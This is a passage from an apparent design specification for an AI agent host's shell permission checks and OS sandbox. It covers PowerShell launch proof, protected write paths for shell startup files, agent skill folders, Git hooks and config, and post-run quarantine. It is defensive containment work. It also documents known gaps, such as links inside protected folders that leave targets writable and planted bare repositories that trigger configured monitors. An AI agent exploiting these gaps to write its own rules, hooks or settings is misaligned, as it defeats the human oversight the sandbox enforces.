the original command; there is no discovery fallback. Sandboxed execution
uses the same startup preparation inside its isolated profile.

Outer PowerShell line and block comments are unproven because comment syntax
can carry directives processed before the initialization prelude. The lexer
records their presence and retains its full visible-floor pass; it does not
enumerate directive names or treat an unknown directive as inert. Quoted `#`
text remains literal argument data.

A protected executable alone does not establish Windows startup proof. The
sandboxed MXC tool launch pins System32 Windows PowerShell startup with
`-NoProfile` and `-NonInteractive`; static in-project writes use the tree's
sandbox-auto lane in Default chat turns and in auto. Host, sandbox-off, partial sandbox and unknown
launch paths remain unproven, as do modern Windows installations. The legacy
console's user-registry session-configuration gap is accepted by owner decision
(2026-11-06), treating its `-NoProfile` launch as equivalent to the reference
host launch, including the pinned MXC path. The gap is not proven closed; it is
accepted uncertainty, not a verified exploit. Modern Windows user JSON can select an endpoint before the prelude. Ordinary
CurrentUser execution policy alone is not the reason for refusal. No exact
rule, saved grant or broad allow upgrades an unproven startup path into proof.
The permission tree routes unproven execution separately from that proof. Executable admission remains
independent and required before any parser spawn. Administrative policy is host
trust only where user or agent mutation is excluded. Elevated processes cannot
prove an installation immutable to themselves.

An unpinned host AST parser starts only after genuine one-shot host authority
is verified and consumed, and only if executable admission independently
succeeds. MXC performs its AST inspection inside a separate confined invocation,
then applies existing structural/path gates before execution. Its internal
parser response has a separate 1 MiB byte limit; truncation or an
oversized response is a parser failure, never a partial proof. Native preflight
is deferred on unpinned paths. A pinned path retains the original full-text
literal-evaluation exact exception.

Starting the command's container beside the parser was tried and is not done. A
text run inside an already started PowerShell does not behave like `-Command`
(exit codes, error texts, `$MyInvocation`). A small waiting program that starts
PowerShell after the decision did in a trial outside a container. It would save
an estimated 0.4 to 0.7 seconds, but a refused command throws the early
container away. Look at it again when one command's file state is read only once.

Nested launchers use one generic admission operation over declarative recipes
in [verified-launcher-argv.ts](../../src/permissions/rules/verified-launcher-argv.ts).
Every recipe must close executable installation, startup inputs, exact argv and
the effective child environment, then bind that plan through the same host-only
handle. Program names select recipe data, never program-specific proof branches.
The outer host's startup proof does not transfer to a child runtime.

| Runtime recipe | Status |
| --- | --- |
| macOS/Linux `bash --noprofile --norc -p -c CODE` | Eligible only on `darwin`/`linux` with shared absolute-image proof and the matching host handle; exactly one nonempty literal payload and no option/argument tail |
| Python | `unproven`; adjacent `._pth`/`pyvenv.cfg` and runtime-library/search-root closure are unresolved |
| fish | `unproven`; installation data/function roots and startup behavior are unresolved |
| Node | `unproven`; owned crypto startup configuration and dependency closure are unresolved |
| Nested PowerShell | `unproven`; private configuration resources and the outer preparation recipe are not reproduced by a nested recipe |
| zsh | `unproven`; unavoidable build-selected system startup input is unresolved |
| Windows PowerShell | `unproven`; Windows startup configuration proof is unresolved |

The Bash recipe suppresses profile/rc loading and inherited startup files,
functions and shell-option imports. The simple-command restriction governs
the outer launcher; payload syntax stays opaque and its effects are not
inferred. Literal-evaluation evidence describes the complete original command;
applicable rules and modes are evaluated by the permission pipeline. No nested
form gains static proof merely from an approval. Script-file, module, stdin, interactive,
encoded, abbreviated and alternative startup modes remain unproven.
Visible outer path, credential and sink operands retain their floors; payload
contents do not supply operands to that inspection.

System-scope startup files count as host-trusted only when their installation
and permissions exclude user and agent mutation. A location called system-wide
is not sufficient. Recipe guards must cover adjacent configuration and all
startup dependencies; flags alone cannot supply that closure. Local
configuration that can choose code, modules or additional arguments is not an
accepted residual.

Local transcript-file writes are an accepted host-trust residual. They do
not, by themselves, revoke cmdlet automatic allowance. This residual grants
no exception for configuration that selects modules, code or execution policy.

Package task, exec and runner forms have no positive-proof grammar because
their implicit configuration can choose startup code and execution options.
They remain in raw rule identity for detection and narrowing rules, but never
supply an allow rule. No runner-option suffix heuristic supplies proof.
Interpreter file forms have no positive grammar;
module, stdin, interactive and other runtime modes remain unproven.

Shell rules are dialect-scoped: `Bash(...)` rules match bash and
`PowerShell(...)` rules match PowerShell (owner decision 2026-10-25), each at
user, project or session scope. Exact command rules preserve every literal raw
word, including the complete program token, module qualifier, case, quote style
and contents. Only whitespace between words is normalized. No command head or
argument is unquoted, requoted, case-folded, basename-collapsed or value-converted
for exact identity. Thus `Alpha\Invoke-Probe` and `Beta\Invoke-Probe`, case
variants, `Write-Output '0x10'` and `Write-Output 0x10` are distinct keys.
Module/basename/case normalization belongs only to detection, effect analysis
and conservative deny/ask matching, never exact allow keys.

Fresh shell allows, including session rules, record `shellRuleVersion: 1`,
owned by `SHELL_RULE_CANONICAL_VERSION` in
`src/shared/shell-rule-version.ts`. Unversioned and wrong-version shell allows
remain silently inert in all scopes. Reads and unrelated writes preserve them
without stamping a current version. There is no migration, new error,
invalid-rule marker or UI flow for these rows. Lost old quote provenance is not
reconstructed; a fresh user-authored rule is required to grant current-format
authority. Deny and ask rules retain their narrowing authority regardless of
version.

Applicable exact, prefix and other shell rules retain deny-before-ask-before-allow precedence under the [decision tree](permission-decision-tree.md). Rule matching never supplies static proof. Host-shell execution and escalation use ordinary mode/human routing; there is no separate exact-only host-shell authorization matrix.

PowerShell launcher detection checks the whole command, including launcher
names inside quoted strings and across pipelines or sequences. Once a launcher
word is seen, every later token must pass a positive character proof after shell
quote removal: each code point must be a Unicode letter, number, punctuation,
symbol, or U+0020 ASCII space. Other separators, controls, combining marks and
unassigned code points make the command unproven. Hangul letters remain literal.
This proof does not infer an argument binder's whitespace behavior.

Only tokens that pass the character proof receive the deliberate encoded-option
overmatch: remove leading ASCII hyphens, slashes and U+2013/U+2014/U+2015 dashes,
then lowercase; an e-leading result is unproven. Thus `-ExecutionPolicy` also
asks. The scan never stops at `-File`, `--` or quoted separators, requires no
operand, and uses no wrapper list or recursive dialect parser. Module/basename,
executable-extension and case normalization are detection-only. Visible literal
file/stdin/network indirection for a simple invocation otherwise remains
eligible under the static contract above; runtime argv production remains
unproven. Literal evaluation payloads retain their limited opaque-payload
evidence; other dynamic forms remain unproven.

PowerShell cmdlet argv uses its own closed parameter grammar. Unsupported
parameters, including non-ASCII dash spellings, are unproven. The registered
HTTP cmdlets mark a possible write only when the recognized `-OutFile` parameter
is present; credential-store admission and ordinary upload guardrails remain independent. This argv
proof is separate from the launcher-wide encoded-option character proof above.

The Lane A heredoc data allowance requires every heredoc operator in the whole
original command to have a quoted delimiter, including `<<'X'`, `<<"X"` and
`<<\X`. One unquoted delimiter cancels the allowance for every body. In that
case, all text after the first heredoc operator's line receives the normal
literal checks and the command remains within the normal 8,000-character cap.
Plain unquoted bodies without expansion remain eligible through those checks.
Body extent comes from analysis of the original source: no body is deleted, no
remaining text is reparsed as proof, and no separate line-continuation reader is
used. Unsafe or ambiguous syntax fails closed.

Quoted bodies also require no known code-consuming receiver. The single static
pass identifies those receivers without inspecting body contents. Known consumers
remain unproven and keep the 65,536-character cap;
an unknown receiver or receiver grammar is also unproven. Literal data writes
remain eligible only when the receiver's registered grammar consumes every
argument. Aggregate data body bytes stay within 64 KiB and the executable
envelope within 65,536 characters. Eligible bodies are retained as original
source slices and scanned only to locate terminator lines, never for general
code/floor inspection. Lane B always caps the complete original command at
2,000 characters.

Each permission request obtains one lexical representation from the original
grammar and performs one static pass. Literal token facts, index-range argv views
and stored-rule parses are reused within that request. Successful analysis is
not cached across requests. The default positive argv proof is owned by
`src/permissions/rules/shell-argument-grammar.ts`; sealed native plans extend it
through the verified executable contract above. Unknown commands and grammar
remainders do not fall back to a negative-danger scan.

One amount of work bounds a pass over a command, `ANALYSIS_WORK_LIMIT` in
`src/shared/shell-analysis-limits.ts`, so a long ordinary script is judged like
a short one. Everything spends from it by what it costs: each executable
word/value record of the grammar, the steps and values of the path evidence, the
comparison of file patterns with the protected places, and the reading of each
nested command or PowerShell statement. Nested commands share the amount of the
command that contains them. Empty assignments and declaration heads also
contribute records; literal quoted body data does not. The parser stops at the
number of records the whole amount pays for, before expensive result
serialization, and keeps its own structural safety limits. With a saved
PowerShell deny rule, an over-limit or unreadable PowerShell command is refused
at admission in every mode. The fallback reason is `shell-analysis-limit` when
no conclusive deny or earlier admission check has supplied the result. The
refusal produces no ask-rule evidence and offers no review or approval. Without
a saved PowerShell deny, an over-limit command reaches the analysis-limit floor
when other admission and deny checks pass. Unreadable syntax within the limit
continues through the ordinary decision pipeline.

When a shell command reaches the analysis-limit floor, both contained and host
routes require one-time human approval in every mode. The floor offers no
session grant, and headless requests are denied. The card displays the full
command and states that the portion past the limit was unchecked. One approval
covers the whole command. The shell tool's own re-check accepts that verdict. The
2,000-character reusable-rule limit alone does not stop path evidence
collection or create a forced floor. Ordinary runtime opacity within the safety
budget continues through the mode stage.

On an unsandboxed host shell a `cd` may fail when the command runs: its
directory can be missing, removed or replaced by a link by then. The path check
therefore follows both outcomes of each such `cd`, the shell staying where it
was and the shell having moved, and checks every later relative operand against
each. In the Windows host POSIX shell a removed working directory keeps
resolving relative operands lexically
from its old path, and a later `cd` from there may land anywhere, so every
`cd` that is not to an ancestor of the current directory is followed both
ways, inside a failed branch too. A branch that `|| exit`, `set -e` or
`exit` ends is not followed. When the command leaves its starting directory
through a failed branch, the branch ends there if an ask comes before every
command on that route anyway; with the sandbox off, and for a command the
agent sends to the user's own host terminal, nothing asks first, so the branch goes on
and checks its writes. Exhausting the branch budget leaves the command unproven, and the mode answers
it as for other runtime opacity; when the path-evidence pass also runs out of
budget, the analysis-limit rule above applies instead. A
session's working directory moves to the directory a run reports only when
that run exits 0; any other run leaves it where it was.

Quoted literal data is retained as an original source slice. The lexer scans
it only to locate its terminator lines; it does not turn body contents into
ordinary words, run launcher detection over them, or include them in the
executable-token count. Unquoted or mixed heredocs keep the normal analysis
path. No host-side shadow lexer predicts grammar work or body extents.

Floor inspection reuses request-local canonical-path results and catalogue
matches for literal operands. The decision has no work counter, elapsed-time
cutoff or worker timeout as an authority input. Diagnostic counters may assert
linear work in tests but cannot affect a verdict. Admission
is bounded by the character, data and total-token limits; timing checks are
regression tests and have no production decision authority.

The sink catalogue remains a host policy floor, including for unsandboxed
commands. The [shell sandbox policy](#os-shell-sandbox-policy) owns the OS
boundary and proxy approval contract. Classification evidence alone does not
prove native confinement or egress enforcement.
The [implementation design](../design/permissions-always-allow-and-judge.md#shell-classification-buckets)
records the retained credential and sink coverage. The guest risk grading below
is a separate contract.

## Shell Execution And Explicit Host Approval

### OS shell sandbox policy

This policy applies to builtin Bash and PowerShell tool invocations. Workspace
PTYs retain the [terminal policy](#commands-typed-into-a-workspace-terminal),
including their own attributed domain approvals and socket policy.
The user terminal's host shell is a separate surface.

`features.osToolSandbox` defaults to `true` on all supported desktop platforms, including win32 (see the [owner decision 2026-11-02](permission-decision-tree.md)). Loading
settings preserves an explicit stored `true` or `false`; the platform default
applies only when the value is absent. A setting expresses activation intent,
while successful capability probing establishes availability. Unavailability
has a machine-readable reason and is logged once for the activation attempt.
An explicit `AVE_SANDBOX_ENABLED=1` request aborts startup on macOS and Linux
if activation fails. Settings/default activation instead warns and continues
without OS isolation; Windows also warns and continues when unavailable.

The existing host-issued
[`HostShellExecutionPlan`](../../src/permissions/host-shell-execution-plan.ts)
is the invocation's source of execution state. Its `sandboxed` field is true
only when the sandbox is enabled, the capability probe passed and the selected
command will use the verified confined shell route. `executionMode: "host"`
requests and unavailable confinement carry `sandboxed: false`; any excluded
command or retry that runs outside confinement must use that same state.
The field participates in the plan's audit projection and
cache identity. Permission consumers receive the plan before deciding; neither
a renderer flag nor a process-wide capability can establish that a particular
command will run sandboxed. This state contract does not redefine command-rule
matching or approval precedence.

On macOS and Linux, a press of the person, at the desktop or from a paired
computer of their own, can turn isolation off for an
open conversation's Bash and PowerShell commands while the shell sandbox was
requested at boot. The conversation's choice is memory-only and ends with the
conversation or process, and with the pairing it was made over. The invocation runner reads the exact session's
choice when issuing the shell plan. A bound remote owner in that conversation
uses the same issued route and passes the existing live identity checks.
Nobody else can change the route. Environment-forced shell
isolation, pending Ave home trust and withheld session authority prevent a
change. The exclusive workload broker disables the control and uses its
isolated workload for commands. Conversation status and turn context reflect
the broker restriction even if the conversation previously selected host execution.

The conversation host plan records `disabled-for-conversation` without
changing boot intent. Its path through the [permission decision
tree](permission-decision-tree.md) preserves admission, deny and ask rules,
approval memory, mode, the reviewer and all human-only floors. The approval
card, block and audit identify the issued route. Host commands run with the
desktop user's filesystem and network access, outside the shell egress proxy.
The contained and conversation-host plans use distinct remembered-approval
keys. The issued plan binds the conversation choice from planning through
launch. A route change retires any open card for the old selection and
restarts authorization for the same pending invocation. The current decision
determines whether a new card is needed. An already started command, including
a background shell, keeps the plan it started with.

A failed native filesystem sandbox attempt may have partially changed state. Only a host-branded, per-command attributed filesystem denial bound to the exact command and cwd can request escalation. The executor creates a distinct host invocation, reruns admission/rules/floors/mode/review and obtains any required normal approval before a single host effect. The card warns that the first attempt may have partially executed. No host replay occurs on cancellation, timeout, a newly applicable deny or a mismatched command. A headless ordinary request reviews first in auto; a human fallback denies with no-retry guidance.

Stderr text, copied/serialized evidence, arbitrary metadata, unrelated native records and plugin/MCP results cannot mint escalation authority. A macOS or Linux container result carries command output, policy notices and attributed relay denials. Filesystem failures on these routes keep their original result because the container launch supplies no trusted per-command filesystem-denial record. Windows also supplies no trusted record for this bridge. A separate explicit host request follows normal approval. The controlled executor tests exercise policy orchestration with host-issued evidence. Worker capability grants and native protected-path denies are not relaxed in place; the host request is a fresh decision for a distinct execution plan. See the [executor escalation tests](../../src/tools/__tests__/executor-sandbox-escalation.test.ts) for request/result identity and effect-count coverage.

Host-shipped JavaScript scripts use the [host runtime descriptor](../../src/main/host-script-runtime.ts), exposed as `javascriptRuntime` and `bundledScriptsDirectory` in the model's **Application paths (JSON)**. With `ELECTRON_RUN_AS_NODE=1`, only the exact host runtime and a verified direct first script operand receive read roles. The script must be a direct bundled CommonJS file matching the build manifest's SHA-256; arbitrary interpreters, traversal/namespace aliases and later data operands receive no such exemption. Workbook/request paths and redirections still pass ordinary path policy, permission and approval gates. Runtime directory reads are bound only for the admitted runtime/script pair, add no write roots and do not pierce protected read floors. The host script directory is write-denied in both host policy and native confinement, including beneath an admitted workspace. User-shadowable skill instructions cannot supply these trusted paths. The [workbook editing design](xlsx-skill-editing.md#execution-and-delivery) owns its script delivery and command examples.

Sandbox writes are limited to the invocation's admitted project roots and
temporary directories. Mandatory write denies protect these entries beneath
each admitted write root, taking precedence over grants:

- `.bashrc`, `.zshrc`, `.profile`, `.bash_profile` and `.zprofile`;
- `.gitconfig` and the repository control paths defined below;
- `.vscode/**`;
- `.envrc`, `.mise.toml`, `mise.toml`, `.tool-versions`, `.npmrc`, `.yarnrc.yml`,
  `bunfig.toml` and `.husky/**`;
- all of `.agents`, which holds the skills, commands and plugins agent hosts
  load, and `.ave/commands` and `.ave/hooks`, which Ave loads. Other agents'
  folders such as `.claude` and `.codex` are not on this floor, and the file
  tools do not ask about them: each host protects its own (owner decision
  2026-11-25). Linux and Windows carry a row for each of these exact paths at
  each admitted write root. On macOS
  rules appended to the Seatbelt profile, anchored at the write roots, deny the
  same entries, and also refuse to create, remove or rename `.ave` directly
  beneath a root, so its parts cannot be moved out from under their names;
- configured `core.hooksPath` directories, including absent targets and their
  physical symlink targets;
- Ave settings, permission settings, rules, policies and approval grants, with
  paths derived from their owning stores rather than copied filenames.

Links and this floor. A protected entry that is a link, or is reached through
links, is held where it resolves. On macOS every name the resolution of
`.agents`, `.ave/commands` or `.ave/hooks` looks up, whether a link, a real
folder, a folder a `..` climbs out of or the first absent name, can be neither
created, removed nor renamed, so the entry cannot be made to resolve somewhere
new while the command runs. The target becomes read-only to confined shells whatever it is:
`.agents -> .claude` makes `.claude` read-only to them. When such a link
resolves to a work folder or to a folder that holds one, the wrap is refused
with a named reason, because denying the target would deny the work folder.

Known limit, for every entry on this floor on every platform (`.vscode`,
`.git/hooks`, the Linux rows and the macOS rules alike): a deny names a path,
so a link *inside* a protected folder that leads out of it, such as
`.agents/skills -> ../.claude/skills` or a file link under `.ave/commands`,
leaves its target writable at the target's own path. The link itself cannot be
changed, and the host loads whatever the target then holds.

On macOS, the profile protects paths matching `srt-sock-*` against writes.
When a write root holds the Ave home or a confined process's private root,
the profile denies writes outside the command's own writable subpaths.
Linux applies the private-root mask with mounts.

On Windows the container receives the exact protected-name rows for each
writable directory, including physical targets of supported links. A link to
the `.ave` directory, a write root or an ancestor of either refuses the launch.
The container makes a present entry read-only unless a read deny also applies.
It denies a missing child by name when its parent exists. A project without
`.ave` keeps its write grant, and `.ave/commands` and `.ave/hooks` end
`watched`: no directory watch is armed, and no deny is placed on `.ave`.
If either exists at shell exit, at holder release, or when a host-side
consumer of the project is about to run, that child is quarantined,
preserving the carrier and any siblings. The disposable process home
supplies its own `.ave` so the two child denies can be exact there. Holder
staging on Windows instead denies the absent `.ave` by name, which covers
both children without a writable directory between them and the staging
root (see the ancestor-rename admission in
[windows-extension-policy-contract.md](../design/windows-extension-policy-contract.md)).

Findings from holder release, a host consumer check, or a shell job whose
result already returned are logged and can reach the user in a later
Windows sandboxed command result when it runs the sweep. The receipt
identifies the original and quarantine paths. After inspecting the entry
and letting the sandboxed runs using the workspace end, a user can move the
entry back to its original path. The list and restore handlers are exposed
through host IPC, with user keyboard intent required for restore.

The ACL-backed route requires existing entries so it can stamp write denies
before admitting a covering grant. A missing entry refuses the grant with a
message naming the path. Neither route creates a protected entry to carry a
deny. If an already live ACL-backed writer can reach an entry that becomes
absent, the [protected-name check](architecture.md#ave-home-boundary-and-protected-name-mechanics)
remains a cleanup safeguard. Quarantine verifies the parent and moves only the
protected child.

Loader denies apply to isolated processes through the common filesystem policy,
including command blocks and worker confinement when enabled.
They do not interpose on commands the user types into a host terminal. Existing
loader trust prompts remain independent of these write denies. Hook discovery
reads bounded regular configuration files without running repository programs.
It includes repository ancestry, linked-worktree/common configuration, inherited
home/XDG/system configuration and explicit configuration-file environment
overrides. Conditional includes are conservatively included regardless of their
current condition. Configuration sources, include sources, configured hook
directories and physical aliases remain protected; relative hook paths cover
both the worktree and metadata working directories. Unsupported path interpolation,
named-home expansion, invalid escapes and exhausted read/include budgets refuse
policy preparation instead of leaving an unknown target writable. Conventional
system locations and explicit overrides are inspected; custom compiled-in system
configuration prefixes require an explicit system-config override. The Unix
loader paths retain creation protection on Linux rather than using its special
Git-metadata quarantine exception.

The existing sensitive-write floor owns real-home startup-file protection; the
root-relative policy does not maintain a second real-home filename list.
Denies cover creation when a protected path does not yet exist and modification
of existing content wherever the backend can represent the path. The Windows
missing-carrier case above and the Linux Git metadata policy below use quarantine
after creation. Linux mounts only existing Git controls and quarantines newly created
controls after the invocation. Startup-file and application-store denies retain
their existing creation protection. The
[write policy](../../src/permissions/sandbox-write-policy.ts) retains both a
protected entry and its canonical target when it is a link. An existing regular
`.git` pointer file remains write-denied. Its resolved metadata directory and linked
worktree common directory receive the same control-path protection, including
the `gitdir` and `commondir` records that could redirect later discovery.
Ordinary data in those directories is writable only when already admitted;
resolving a pointer grants no new write root. Controls remain protected when their
targets are outside the current write grants. Metadata discovery reads regular
files without executing a command. A symbolic `.git` marker of a write root refuses preparation.
Derived metadata paths containing pattern characters remain literal paths;
macOS denies include absent targets, while Linux Git deny mounts require an
existing entry. Reads have limits of 64 KiB per file and 1 MiB
across the invocation. Exceeding either metadata limit refuses preparation.
Metadata must round-trip as UTF-8; only terminal CR/LF delimiters are removed,
so spaces, tabs and nonbreaking spaces remain path data. Physical resolution
follows links before parent components and preserves filesystem spelling.
Metadata routing inspects at most 64 components; missing-path resolution is
bounded at 64 ancestors. On macOS, existing routing links receive literal
entry pins.
On Linux, the same bounded inspection covers mandatory control paths and
the existing sensitive-write floor, whose paths still come from their owning stores.
A bind mount follows the link instead of protecting its directory
entry, so every write grant containing the routing link's parent is removed.
Independent child and sibling grants remain; an ordinary write grant on that
same parent cannot coexist with this protection. Non-Git sensitive-write
protection can also protect the first missing component of a missing target.
An unresolved parent component beyond a missing ancestor refuses preparation.
Linux does not replay routing links as deny binds; target denies remain with
their existing owners so a link cannot mask an unrelated target subtree.
Symbolic `.git` marker entries refuse preparation; linked worktrees use
regular pointer files.
Unexpected discovery failures fail closed, either by refusing preparation or
removing the affected root's write grant rather than trusting partial results.
`buildMandatorySandboxWritePolicy` returns the retained `allowWrite` roots and
mandatory `denyWrite` entries in the existing filesystem configuration. The
[sandbox wrapper](../../src/permissions/os-sandbox.ts) composes these denies
with the existing sensitive write floor for each invocation. Store-owned paths
come from the [application settings store](../../src/data/settings-store.ts),
[permission settings store](../../src/permissions/permission-settings-store.ts),
[global rule store](../../src/permissions/rules/rule-files.ts) and
[project rule store](../../src/permissions/rules/project-rule-files.ts).
The same boundary covers policy files and saved permission and egress grants.
Relocation of a store must relocate its protection too. A command cannot
rewrite its own settings, rules or exclusions through a broader grant.

#### Repository metadata

An existing `.git` directory is writable within an admitted root. Git can update
objects, refs, the index, `HEAD`, logs and `COMMIT_EDITMSG`, so ordinary commit,
branch, stash and merge operations can run inside confinement. The sandbox
continues to protect configuration, executable hooks and discovery records.
In the table, a protected entry is denied on macOS even when absent. On Linux,
an entry present during preparation is deny-mounted; an entry absent then may
be created during execution and is quarantined after confirmed exit:

| Path relative to a repository metadata directory | Write policy |
| --- | --- |
| `hooks/**`, `config`, `config.worktree` | Protected configuration and executable hooks. |
| `modules/**/hooks/**`, `modules/**/config`, `modules/**/config.worktree` | Protected submodule controls, including future entries where backend patterns apply. The submodule stores of a linked worktree, `worktrees/*/modules/**`, are protected the same way. What their configuration points to is held as for the repository itself. All submodule stores and linked worktrees share one limit. A store whose rows do not fit stays read-only. When there are more stores than the limit allows to read, the write roots that hold the repository lose their write access and the command result names them. |
| `modules` and `worktrees` themselves, at every level | Read-only, except the stores in them: a folder in `modules` with a regular `config` file, and each folder directly in `worktrees`. Anything else in them, such as a group folder or a name Ave does not recognize, is read-only. |
| The `.git` file and a relative hook folder of each checkout that a store names | Protected when they lie in a write root. |
| `worktrees/*/config.worktree`, `worktrees/*/commondir`, `worktrees/*/gitdir` | Protected linked-worktree configuration and discovery, for every linked worktree. |
| `commondir`, `gitdir` and a checkout's regular `.git` pointer file | Protected routing entries, including already resolved control targets. |
| `objects/info/alternates`, `objects/info/http-alternates` | Protected object-store paths and alternate URLs. |
| `worktrees/*/ave.id`, `ave-pins` | Protected anchors and pins by which a template run holds its worktree registrations. |
| `remotes/**`, `branches/**` | Protected legacy remote URL and refspec definitions; these are configuration-equivalent routing inputs. |
| `info/attributes` | Linux protects this control; macOS retains writable attributes as described below. |
| `objects/**`, `refs/**`, `index`, `HEAD`, `logs/**`, `COMMIT_EDITMSG` | Writable subject to the control-path exceptions. |

A `.git` entry absent when a command is prepared remains blocked from creation
on macOS. Repository initialization and cloning there require the existing
[explicit host execution route](#shell-execution-and-explicit-host-approval).
A protected-path failure reports: "`.git` metadata is protected; rerun outside
the sandbox after approval". The caller must submit `executionMode: "host"`
with a justification for that exact action; no automatic unsandboxed retry,
parallel approval path or lasting sandbox disable is introduced. Metadata
protection does not change command-rule interpretation.

On Linux, an absent `.git` entry is not a deny-mount target. Initialization or
cloning can create it inside the current invocation; successful post-exit
quarantine moves the new marker or metadata directory out of the write root
and reports where it can be restored. It is temporary access during that
invocation, not a persistent repository grant. Existing repositories retain
ordinary object, ref, index and `HEAD` writes without creating absent routing
files as mount points: a missing `commondir`, for example, remains absent when
Git reads it.

The additional-file audit follows the
[repository layout manual](https://git-scm.com/docs/gitrepository-layout#_description).
`info/` is not denied as a whole. `info/exclude`, `info/sparse-checkout`,
`info/refs` and `objects/info/packs` contain patterns or repository data rather
than command definitions. `info/grafts` changes apparent ancestry, like
writable replacement refs, and is not treated as code or configuration
injection. On macOS `info/attributes` remains writable: an attribute selects a
driver, while its clean, smudge, process, merge or diff command must already be
defined in configuration. The
[attribute manual](https://git-scm.com/docs/gitattributes#_filter) documents this
separation; existing trusted drivers can still run when selected. Linux treats
`info/attributes` as a protected control: an existing file is denied, and a new
file is quarantined after execution. This limits persistence of a new driver
selection without claiming that it cannot run during that invocation. Alternates
are protected for routing integrity, without claiming that their contents are
executable commands. The [fetch manual](https://git-scm.com/docs/git-fetch#REMOTES)
documents the legacy `remotes/` and `branches/` files as alternatives to remote
configuration. Their URLs can select transport helpers, so those subtrees are
protected alongside configuration.

Ordinary writes to existing Git metadata directories remain available.
macOS denies nested controls with case-insensitive patterns and prevents
creation of missing `.git` entries. Linux and Windows do not protect nested
repositories. In the contained Windows shell a missing `.git` at a writable root
loses its deny when a folder above it, up to an enclosing writable root, has a
`.git`, so git in a folder of the project finds the project's repository. The
project's own missing `.git` always stays denied. Linux quarantines newly created controls of the write root's own
repository after exit.

#### Bare layouts and host Git

For each write root outside a repository, macOS denies top-level `HEAD`,
`objects`, `refs` and `config`; it also denies `hooks` when `HEAD` already
exists. Linux does not bind-mount missing bare-layout entries, because doing
so would create host files. Before each invocation it classifies the roots and
snapshots which of these entries are absent. After exit it quarantines newly
appeared `HEAD`, `objects`, `refs` and `config`, including nonempty contents;
it also quarantines a newly appeared `hooks` when `HEAD` is present at cleanup.
Pre-command entries are preserved, and a changed root identity prevents moving
through a substituted root. Absence at preparation does not prove which
process created an entry: a concurrent editor or user terminal can create a
reserved name that this sweep then moves. Quarantine preserves that entry
instead of deleting potentially unrelated work. It is a post-command response,
not a write denial while the process runs.

The shared quarantine helper uses Ave's private `sandbox-quarantine` feature
namespace and a unique timestamped slot for each invocation. Each entry moves
by atomic rename on the same filesystem, using the shared atomic staging
helper. A symbolic link moves as a link; its target is never followed.
Cross-device or other rename failures are logged and fail clearly without a
copy or delete fallback. Earlier successful moves remain recoverable if a
later move fails. The existing result annotator and terminal output carry a
notice listing each original path and its quarantine destination, with an
instruction to inspect the entry and move it back to its original path when
restoring it. The tool result includes the notice. Quarantine failures make an
otherwise successful shell result an error with `sandboxCleanupFailed`
metadata. A post-spawn process error can return before child termination; its
later quarantine outcome is logged after exit rather than changing that
already returned error result.

The Linux sweep covers each write root's own repository: a new or replaced
`.git`, control names that were absent before the command, and a resolved store that did not exist. It
follows no new pointer or link. It is restricted to the final effective write
roots, excludes read- or write-denied control subtrees and preserves pre-existing
entries. Resolving an external store does not authorize quarantining
controls the command could not write. For a previously unresolved trusted
store, cleanup moves its newly appeared first missing ancestor as an entry;
a new routing link never selects the linked target for relocation. Quarantine
does not roll back other data writes permitted during the invocation.
If moving an entire marker or store
would include a protected descendant, cleanup fails visibly and retains its
hold rather than moving protected state.
Preparation also refuses deny patterns that cleanup cannot represent safely,
including character classes and patterns combining POSIX backslashes with
wildcards. It never treats an unsupported pattern as a successful empty sweep.
A failed sweep reports failure rather than
claiming that all new controls were quarantined. These guarantees describe a
successful post-exit sweep: controls can be visible during execution, and
concurrent processes or a failed sweep can observe or leave them in place.

Every Ave-owned Git subprocess uses the shared argument builder in
[host-git.ts](../../src/shared/host-git.ts), including marketplace operations,
ignore queries, runtime admission and version probes. It supplies `safe.bareRepository=explicit`,
`core.fsmonitor=false` and a neutralized `core.hooksPath` on each invocation,
while retaining the caller's environment, credential and transport gates.
Hooks may be enabled only by an explicit caller policy for a demonstrated
requirement. Sandboxed agent commands and user-entered terminal commands do
not acquire host authority through this helper.

Linux invocation preparation also registers canonical retained write roots
with `holdSandboxGitWrites` after taking its metadata snapshot and before
spawning the child. The shared `isHostGitWorkspaceAvailable` check defers
queries in overlapping roots, including ancestor or descendant workspaces;
independent siblings remain available. The synchronous project-instruction
`check-ignore` host service reads user-project metadata. While a hold is active,
it returns its conservative "not ignored" answer without spawning Git or
memoizing that temporary answer. Future Ave-owned callers that read
user-workspace Git metadata must use the same availability check as well as the
shared argument builder. These separately governed host services supply no
shell-classifier Git proof or user-tool admission.

The invocation releases its hold only after quarantine succeeds. A failed
cleanup retains the hold for that host process's remaining lifetime, deferring
the coordinated query when its checkout root overlaps a held root.
Overlapping invocations have independent holds; releasing one does not release
another. Holds compare canonical checkout-root paths and also block requests
spelled through a held path after it is retargeted. They do not track every
checkout-to-gitdir or commondir relationship. A sibling checkout whose root
does not overlap a hold can still query a changed external metadata store
shared with a held workspace. This is ordering within the current Ave process,
not filesystem isolation for arbitrary Git processes. It neither persists across a host crash
or restart nor cancels Git work already running before the hold. External
editors, user terminals and other processes can still observe newly created
controls during execution or after failed cleanup. The shared Git flags do
not neutralize every configured filter or helper.

The [safe configuration documentation](https://github.com/git/git/blob/7e34d8174dcda3435d1404c9a30bef46afe6c13e/Documentation/config/safe.adoc)
explains that `explicit` refuses implicitly discovered bare repositories while
permitting an explicit `--git-dir` or `GIT_DIR`. The
[breaking-change rationale](https://github.com/git/git/blob/7e34d8174dcda3435d1404c9a30bef46afe6c13e/Documentation/BreakingChanges.adoc#L219-L241)
describes how a planted bare repository can make even a status query execute a
configured monitor. The [core configuration manual](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath)
documents per-command hook neutralization.

IDE integrations and user terminals run their own Git processes and do not
inherit Ave's host helper. A Linux command can expose a planted layout before
quarantine, and forced host termination can prevent the sweep altogether. Recommend
`git config --global safe.bareRepository explicit` for those independent
clients, as recommended by the safe configuration documentation. The setting
does not disable an already configured filter, credential helper or other
trusted command in a normal repository. Linux quarantine limits persistence of
new controls after a successful sweep; it does not make all Git configuration
inert or prevent its use during execution.

#### Preparation and native validation

On Linux, a missing Git control is omitted from deny mounts so preparation
does not manufacture an empty marker, configuration file or routing record on
the host. The carried Linux runtime patch applies this rule to its cwd and
nested mandatory Git candidates as well. The sensitive-write and application-store
protection owners remain
unchanged. Their absent-path protection can still require temporary mount
points. Normal mount-point cleanup is limited to ownership-checked empty
entries; abrupt host termination, including SIGKILL or OOM termination, can
leave residue. Successful normal cleanup does not prove crash cleanup.
Recovery must preserve unrelated, replaced or nonempty paths.

Ave never lists a project's folders to build this policy. It protects the `.git`
at the top of each write root, the metadata and common directories it resolves to,
